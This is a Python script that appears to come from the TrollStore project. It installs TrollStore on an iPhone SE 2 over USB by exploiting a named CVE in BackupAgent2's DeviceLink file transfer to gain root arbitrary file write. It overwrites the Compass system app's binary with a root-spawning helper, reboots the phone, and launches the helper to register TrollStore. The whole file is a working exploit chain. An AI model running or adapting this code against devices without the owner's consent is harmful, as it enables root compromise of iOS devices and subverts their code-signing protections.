#!/usr/bin/env python3
"""Install TrollStore on an iPhone SE 2 (iOS 26.5.2) over USB using pymobiledevice3.

The device is taken over through CVE-2026-84598 (BackupAgent2 DeviceLink
DLSendFile = root arbitrary file write):

  1. overwrite <Compass.app>/Compass with the TrollStore persistence helper
     (built with EMBEDDED_ROOT_HELPER=1, CoreTrust 26.x v2 signature);
  2. reboot the device (BackupAgent2 wedges after every DeviceLink session,
     so a fresh connection needs a reboot);
  3. write <Compass.app>/TrollStore.tar next to it;
  4. launch `com.apple.compass install-trollstore <tar>` with devicectl; the
     helper re-launches itself as root through launchd (Shared/TSRootSpawn.m),
     installs TrollStore.app into its app bundle container and registers it;
  5. launch com.opa334.TrollStore.

Prerequisites (host):
  * pymobiledevice3 (python3.14 -m pip install pymobiledevice3)
  * libimobiledevice tools: idevicediagnostics, ideviceinfo, idevice_id
  * Xcode devicectl (`xcrun devicectl`)
  * a signed helper: ldid -Hsha256 -S<TrollHelper/entitlements.plist> <bin>
    followed by ./RootHelper/.theos/obj/ct261_sign_v2 <bin> (see scripts/)
  * the tar: `make assemble_trollstore` (TrollHelper/Resources/TrollStore.tar)

Usage:
  python3.14 scripts/install_se2.py --helper /path/to/signed/helper
  python3.14 scripts/install_se2.py --helper /path/to/signed/helper --udid <UDID>
"""

import argparse
import asyncio
import os
import pathlib
import subprocess
import sys
import time

from pymobiledevice3.lockdown import create_using_usbmux
from pymobiledevice3.services.mobilebackup2 import Mobilebackup2Service
from pymobiledevice3.services.device_link import DeviceLink

REPO = pathlib.Path(__file__).resolve().parent.parent

# Compass.app bundle container on the SE 2 (a removable system app; can be
# reinstalled from the App Store). The container UUID is per device, override
# with --app-bundle if it differs.
DEFAULT_APP_BUNDLE = "/private/var/containers/Bundle/Application/8A496D16-E4D2-4671-B6EE-ABB5A9C50C9B/Compass.app"
DEFAULT_HELPER = REPO / "TrollHelper/.theos/obj/TrollStorePersistenceHelper.app/TrollStorePersistenceHelper"
DEFAULT_TAR = REPO / "TrollHelper/Resources/TrollStore.tar"
DEFAULT_CHUNK = 256 * 1024
TROLLSTORE_BUNDLE_ID = "com.opa334.TrollStore"
HELPER_BUNDLE_ID = "com.apple.compass"


def log(msg: str) -> None:
    print(f"[install] {msg}", flush=True)


def run(cmd: list[str], check: bool = False) -> subprocess.CompletedProcess:
    return subprocess.run(cmd, text=True, capture_output=True, check=check)


def detect_udid() -> str:
    udid = os.environ.get("TROLLSTORE_UDID")
    if udid:
        return udid
    out = run(["idevice_id", "-l"])
    devices = [line.strip() for line in out.stdout.splitlines() if line.strip()]
    if len(devices) == 1:
        return devices[0]
    if not devices:
        sys.exit("No USB device found; pass --udid or set TROLLSTORE_UDID")
    sys.exit(f"Multiple devices connected ({', '.join(devices)}); pass --udid")


class DeviceLinkSession:
    """One BackupAgent2 / DeviceLink session (pymobiledevice3)."""

    async def __aenter__(self):
        self.lockdown = await create_using_usbmux(serial=self.udid, autopair=False)
        self.mb2 = Mobilebackup2Service(self.lockdown)
        await self.mb2.connect()
        self.svc = self.mb2._service
        self.dl = DeviceLink(self.svc, pathlib.Path("/tmp/trollstore-install"))
        await self.dl.version_exchange()
        await self.mb2.version_exchange(self.dl)
        return self

    def __init__(self, udid: str):
        self.udid = udid

    async def send(self, msg) -> None:
        await self.svc.send_plist(msg)

    async def drain(self, seconds: float = 0.2) -> None:
        end = time.time() + seconds
        while time.time() < end:
            try:
                await asyncio.wait_for(self.svc.recv_plist(), timeout=max(0.05, end - time.time()))
            except Exception:
                return

    async def __aexit__(self, *exc):
        try:
            await self.dl.disconnect()
        except Exception:
            pass
        try:
            await self.mb2.close()
        except Exception:
            pass
        try:
            await self.lockdown.close()
        except Exception:
            pass


async def send_file(udid: str, dest: str, data: bytes, chunk: int) -> None:
    """Write `data` to `dest` on the device via DeviceLink DLSendFile."""
    pieces = [data[i:i + chunk] for i in range(0, len(data), chunk)]
    t0 = time.time()
    async with DeviceLinkSession(udid) as s:
        off = 0
        for i, piece in enumerate(pieces):
            status = 2 if i == len(pieces) - 1 else 1
            await s.send(["DLSendFile", piece, {
                "DLFileDest": dest,
                "DLFileStatusKey": status,
                "DLFileOffsetKey": off,
            }])
            off += len(piece)
            await s.drain(0.01)
        await s.drain(0.5)
    log(f"wrote {dest}: {len(data)} bytes in {len(pieces)} pieces ({time.time() - t0:.1f}s)")


def reboot_and_wait(udid: str, settle: float) -> None:
    log("rebooting device ...")
    run(["idevicediagnostics", "-u", udid, "restart"])
    # Wait until the device is gone, then back up and answering lockdown.
    time.sleep(5)
    deadline = time.time() + 180
    while time.time() < deadline:
        out = run(["ideviceinfo", "-u", udid, "-k", "ProductVersion"])
        if out.returncode == 0 and out.stdout.strip():
            log(f"device is back (iOS {out.stdout.strip()}); settling {settle}s")
            time.sleep(settle)
            return
        time.sleep(3)
    sys.exit("Device did not come back after reboot")


def launch_helper(udid: str, tar_path: str) -> int:
    cmd = [
        "xcrun", "devicectl", "device", "process", "launch",
        "--device", udid, "--console", "--terminate-existing",
        HELPER_BUNDLE_ID, "install-trollstore", tar_path,
    ]
    log("launching helper: " + " ".join(cmd))
    out = run(cmd)
    text = (out.stdout or "") + (out.stderr or "")
    print(text, flush=True)
    ret = None
    for line in text.splitlines():
        line = line.strip()
        if line.startswith("The app terminated with the exit code "):
            try:
                ret = int(line.rsplit(" ", 1)[1].rstrip("."))
            except ValueError:
                pass
        if line.startswith("trollstorehelper returning "):
            try:
                ret = int(line.rsplit(" ", 1)[1])
            except ValueError:
                pass
    if ret is None:
        return 1
    return ret


def launch_trollstore(udid: str) -> None:
    cmd = [
        "xcrun", "devicectl", "device", "process", "launch",
        "--device", udid, "--terminate-existing", TROLLSTORE_BUNDLE_ID,
    ]
    out = run(cmd)
    text = ((out.stdout or "") + (out.stderr or "")).strip()
    if out.returncode == 0:
        log(f"launched {TROLLSTORE_BUNDLE_ID}")
    else:
        log(f"could not launch {TROLLSTORE_BUNDLE_ID}:\n{text}")


def main() -> int:
    ap = argparse.ArgumentParser(description=__doc__, formatter_class=argparse.RawDescriptionHelpFormatter)
    ap.add_argument("--udid", help="device UDID (default: $TROLLSTORE_UDID or the single USB device)")
    ap.add_argument("--app-bundle", default=DEFAULT_APP_BUNDLE, help="target system app bundle path")
    ap.add_argument("--helper", type=pathlib.Path, default=DEFAULT_HELPER, help="signed helper binary")
    ap.add_argument("--tar", type=pathlib.Path, default=DEFAULT_TAR, help="TrollStore.tar")
    ap.add_argument("--chunk", type=int, default=DEFAULT_CHUNK, help="DLSendFile piece size")
    ap.add_argument("--settle", type=float, default=15, help="seconds to wait after the device is back")
    ap.add_argument("--skip-helper", action="store_true", help="do not rewrite the helper (and skip the first reboot)")
    ap.add_argument("--skip-tar", action="store_true", help="do not rewrite TrollStore.tar (and skip the second reboot)")
    ap.add_argument("--no-launch-app", action="store_true", help="do not launch TrollStore at the end")
    args = ap.parse_args()

    udid = args.udid or detect_udid()
    app = args.app_bundle.rstrip("/")
    helper_dest = f"{app}/Compass"
    tar_dest = f"{app}/TrollStore.tar"
    log(f"device {udid}, target {app}")

    if not args.skip_helper:
        if not args.helper.is_file():
            sys.exit(f"helper not found: {args.helper}")
        log(f"helper: {args.helper} ({args.helper.stat().st_size} bytes)")
        asyncio.run(send_file(udid, helper_dest, args.helper.read_bytes(), args.chunk))
        reboot_and_wait(udid, args.settle)

    if not args.skip_tar:
        if not args.tar.is_file():
            sys.exit(f"tar not found: {args.tar}")
        log(f"tar: {args.tar} ({args.tar.stat().st_size} bytes)")
        asyncio.run(send_file(udid, tar_dest, args.tar.read_bytes(), args.chunk))

    ret = launch_helper(udid, tar_dest)
    log(f"helper exit code: {ret}")
    if ret != 0:
        return 1

    if not args.no_launch_app:
        launch_trollstore(udid)
    return 0


if __name__ == "__main__":
    sys.exit(main())
